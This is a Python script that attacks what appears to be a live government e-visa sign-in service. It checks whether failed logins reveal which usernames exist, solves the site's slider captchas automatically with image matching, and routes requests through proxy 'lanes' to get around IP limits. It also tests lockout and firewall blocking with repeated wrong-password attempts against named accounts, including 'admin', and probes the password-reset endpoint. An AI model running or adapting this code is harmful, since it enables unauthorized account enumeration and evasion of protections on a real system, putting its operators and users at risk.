#!/usr/bin/env python3
"""arx14159 calibration: does /api/auth/signin yield an exists-vs-absent oracle?
MODE=calib: 8 captcha'd wrong-password POSTs (4 known EXISTS, 4 synthetic ABSENT)
MODE=nocap: same 8 names with captcha=None
MODE=lockE/MODE=lockA: 5 consecutive attempts on one EXISTS + one ABSENT (order swapped)
Captchas are mined via Cloudflare-preview fetch lanes (not IP-bound)."""
import os, sys, json, time, base64, random, urllib.request, urllib.error, urllib.parse, ssl
import numpy as np, cv2

BASE = 'https://evisa.migration.gov.tm'
UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
HDR = {'User-Agent': UA, 'Accept': 'application/json, text/plain, */*',
       'Accept-Language': 'en-US,en;q=0.9', 'Referer': BASE + '/en/signin', 'Origin': BASE}
HDRJ = dict(HDR); HDRJ['Content-Type'] = 'application/json'
HERE = os.path.dirname(os.path.abspath(__file__))
WD = os.path.join(HERE, 'out'); os.makedirs(WD, exist_ok=True)
JOB = int(os.environ.get('JOB_INDEX', '0'))
MODE = os.environ.get('MODE', 'calib')
SIGGAP = float(os.environ.get('SIGNIN_GAP', '1.2'))
_ctx = ssl.create_default_context()
EV = os.path.join(WD, 'evals_%d.jsonl' % JOB)


def log(m):
    line = time.strftime('%H:%M:%SZ', time.gmtime()) + ' [cal%d %s] %s' % (JOB, MODE, m)
    print(line, flush=True)
    with open(os.path.join(WD, 'log_%d.txt' % JOB), 'a') as f:
        f.write(line + '\n')


def load_lanes():
    out = []
    try:
        d = json.load(open(os.path.join(HERE, 'lanes.json')))
    except Exception:
        return out
    for x in d:
        if isinstance(x, dict) and x.get('host'):
            out.append(x)
        elif isinstance(x, str) and x:
            out.append({'host': x, 'tok': ''})
    return out


LANES = load_lanes()
_li = {'i': random.randrange(len(LANES)) if LANES else 0}


def next_lane():
    if not LANES:
        return None
    l = LANES[_li['i'] % len(LANES)]; _li['i'] += 1
    return l


def req_direct(url, method='GET', headers=None, body=None, timeout=25):
    h = dict(HDR)
    if headers:
        h.update(headers)
    data = body.encode() if isinstance(body, str) else body
    t0 = time.time()
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=_ctx) as resp:
            b = resp.read().decode('utf-8', 'replace')
            return {'st': resp.status, 'body': b, 'ms': int((time.time() - t0) * 1000),
                    'ip': None, 'err': None}
    except urllib.error.HTTPError as e:
        return {'st': e.code, 'body': e.read().decode('utf-8', 'replace'),
                'ms': int((time.time() - t0) * 1000), 'ip': None, 'err': None}
    except Exception as e:
        return {'st': 0, 'body': '', 'ms': int((time.time() - t0) * 1000),
                'ip': None, 'err': repr(e)[:120]}


def req_cf(url, timeout=22):
    l = next_lane()
    if not l:
        return {'st': 0, 'body': '', 'err': 'no-lane'}
    q = urllib.parse.urlencode({'mode': 'fetch', 'u': url, 'm': 'GET'})
    rq = urllib.request.Request('https://%s/?%s' % (l['host'], q),
                                headers={'X-CF-Token': l.get('tok', ''), 'cf-raw-http': 'true',
                                         'User-Agent': UA, 'Accept': 'application/json'})
    try:
        with urllib.request.urlopen(rq, timeout=timeout) as resp:
            b = resp.read().decode('utf-8', 'replace')
            hs = {k.lower(): v for k, v in resp.headers.items()}
            st = hs.get('x-up-status') or resp.status
            return {'st': int(st) if str(st).isdigit() else 0, 'body': b, 'err': None}
    except Exception as e:
        return {'st': 0, 'body': '', 'err': repr(e)[:120]}


def dec(s):
    if ',' in s:
        s = s.split(',', 1)[1]
    return cv2.imdecode(np.frombuffer(base64.b64decode(s), np.uint8), cv2.IMREAD_UNCHANGED)


def solve(d):
    m = dec(d['master_image_base64']); t = dec(d['thumb_image_base64'])
    em = cv2.Canny(cv2.cvtColor(m, cv2.COLOR_BGR2GRAY), 50, 150)
    et = cv2.Canny(cv2.cvtColor(t[:, :, :3], cv2.COLOR_BGR2GRAY), 50, 150)
    y = int(d['display_y']); th, tw = et.shape; best = (-1, 0)
    for x in range(0, em.shape[1] - tw + 1):
        cr = em[y:y + th, x:x + tw]
        if cr.shape != et.shape:
            continue
        s = int(np.count_nonzero(cr & et))
        if s > best[0]:
            best = (s, x)
    if best[0] <= 0:
        return None
    return {'captchaKey': d.get('captcha_key') or d.get('captchaKey'),
            'value': '%d,%d' % (best[1], y), 'id': d.get('id') or 'slide-default'}


def cap(tries=4):
    for i in range(tries):
        r = req_cf(BASE + '/gcapi/v1/public/get-data?id=slide-default')
        try:
            d = json.loads(r['body']).get('data')
        except Exception:
            d = None
        if d:
            c = solve(d)
            if c:
                log('captcha ok %s st=%s' % (c['captchaKey'][:8], r['st']))
                return c
            log('captcha solve miss')
        else:
            log('captcha fetch bad st=%s body=%r' % (r['st'], (r['body'] or '')[:120]))
        time.sleep(0.5)
    return None


def cls_body(b):
    try:
        j = json.loads(b)
    except Exception:
        return 'non-json', ''
    if isinstance(j, dict):
        msg = j.get('message') or j.get('title') or ''
        code = j.get('code')
        tok = bool(j.get('accessToken'))
        return ('token' if tok else 'json'), '%s|%s' % (code, msg[:120])
    return 'json-other', ''


def post_signin(ident, pw, captcha):
    body = json.dumps({'loginIdentifier': ident, 'password': pw,
                       'rememberMe': False, 'captcha': captcha})
    r = req_direct(BASE + '/api/auth/signin', 'POST', HDRJ, body)
    kind, desc = cls_body(r['body'])
    rec = {'ts': round(time.time(), 3), 'job': JOB, 'mode': MODE, 'id': ident, 'pw': pw,
           'captcha': bool(captcha), 'st': r['st'], 'ms': r['ms'], 'kind': kind,
           'desc': desc, 'raw': (r['body'] or '')[:400], 'err': r['err'], 'ip': r.get('ip')}
    with open(EV, 'a') as f:
        f.write(json.dumps(rec, ensure_ascii=False) + '\n')
    log('POST %-12s cap=%d st=%s ms=%d %s %r' % (ident, bool(captcha), r['st'], r['ms'], desc, (r['body'] or '')[:160]))
    return rec


def once(ident, pw, with_cap):
    c = None
    if with_cap:
        c = cap()
        if not c:
            log('NO CAPTCHA for %s' % ident)
    return post_signin(ident, pw, c)


def main():
    ip = req_direct('https://api.ipify.org?format=json')
    log('egress ip %r' % (ip['body'][:80]))
    PW = 'Zz14159x!'
    EX = ['aatayev', 'mfa', 'test2', 'admin']
    AB = ['zzq14159a', 'zzq14159b', 'zzq14159c', 'zzq14159d']
    t0 = time.time()
    if MODE == 'calib':
        for n in EX + AB:
            once(n, PW, True)
            time.sleep(SIGGAP)
    elif MODE == 'nocap':
        for n in EX + AB:
            once(n, PW, False)
            time.sleep(SIGGAP)
    elif MODE == 'oracle':
        names = json.loads(os.environ.get('NAMES', '[]'))
        for n in names:
            body = json.dumps({'loginIdentifier': n, 'password': PW, 'rememberMe': False})
            r = req_direct(BASE + '/api/auth/signin', 'POST', HDRJ, body)
            kind, desc = cls_body(r['body'])
            rec = {'ts': round(time.time(), 3), 'job': JOB, 'mode': MODE, 'id': n, 'pw': PW,
                   'captcha': False, 'st': r['st'], 'ms': r['ms'], 'kind': kind,
                   'desc': desc, 'raw': (r['body'] or '')[:400], 'err': r['err']}
            with open(EV, 'a') as f:
                f.write(json.dumps(rec, ensure_ascii=False) + '\n')
            log('ORC %-32s st=%s ms=%d %r' % (n, r['st'], r['ms'], (r['body'] or '')[:110]))
            time.sleep(SIGGAP)
    elif MODE == 'timing':
        names = json.loads(os.environ.get('NAMES', '[]'))
        for n in names:
            once(n, PW, True)
            time.sleep(SIGGAP)
    elif MODE == 'lockN':
        names = json.loads(os.environ.get('NAMES', '[]'))
        for n in names:
            for k in range(int(os.environ.get('ATTEMPTS', '5'))):
                r = once(n, PW + str(k), True)
                time.sleep(max(SIGGAP, 1.0))
                if 'Blocked' in (r.get('raw') or '') and r.get('st') == 500:
                    log('fortiweb block at attempt %d for %s' % (k + 1, n))
                    break
    elif MODE == 'reqpw':
        cases = json.loads(os.environ.get('NAMES', '[]'))
        for c in cases:
            body = json.dumps(c)
            r = req_direct(BASE + '/api/auth/request-password', 'POST', HDRJ, body)
            kind, desc = cls_body(r['body'])
            rec = {'ts': round(time.time(), 3), 'job': JOB, 'mode': MODE, 'payload': c,
                   'st': r['st'], 'ms': r['ms'], 'kind': kind, 'desc': desc,
                   'raw': (r['body'] or '')[:400], 'err': r['err']}
            with open(EV, 'a') as f:
                f.write(json.dumps(rec, ensure_ascii=False) + '\n')
            log('RPW %-60s st=%s ms=%d %r' % (json.dumps(c)[:60], r['st'], r['ms'], (r['body'] or '')[:100]))
            time.sleep(SIGGAP)
    elif MODE in ('lockE', 'lockA'):
        names = ['test2', 'zzq14159a'] if MODE == 'lockE' else ['zzq14159a', 'test2']
        for n in names:
            for k in range(5):
                r = once(n, PW + str(k), True)
                time.sleep(max(SIGGAP, 1.0))
                if 'Blocked' in (r.get('raw') or ''):
                    log('blocked at attempt %d for %s' % (k + 1, n))
                    break
    summary = {'job': JOB, 'mode': MODE, 'egress': ip['body'][:80], 'dur': round(time.time() - t0, 1)}
    json.dump(summary, open(os.path.join(WD, 'summary_%d.json' % JOB), 'w'), indent=1)
    log('END ' + json.dumps(summary))


if __name__ == '__main__':
    main()
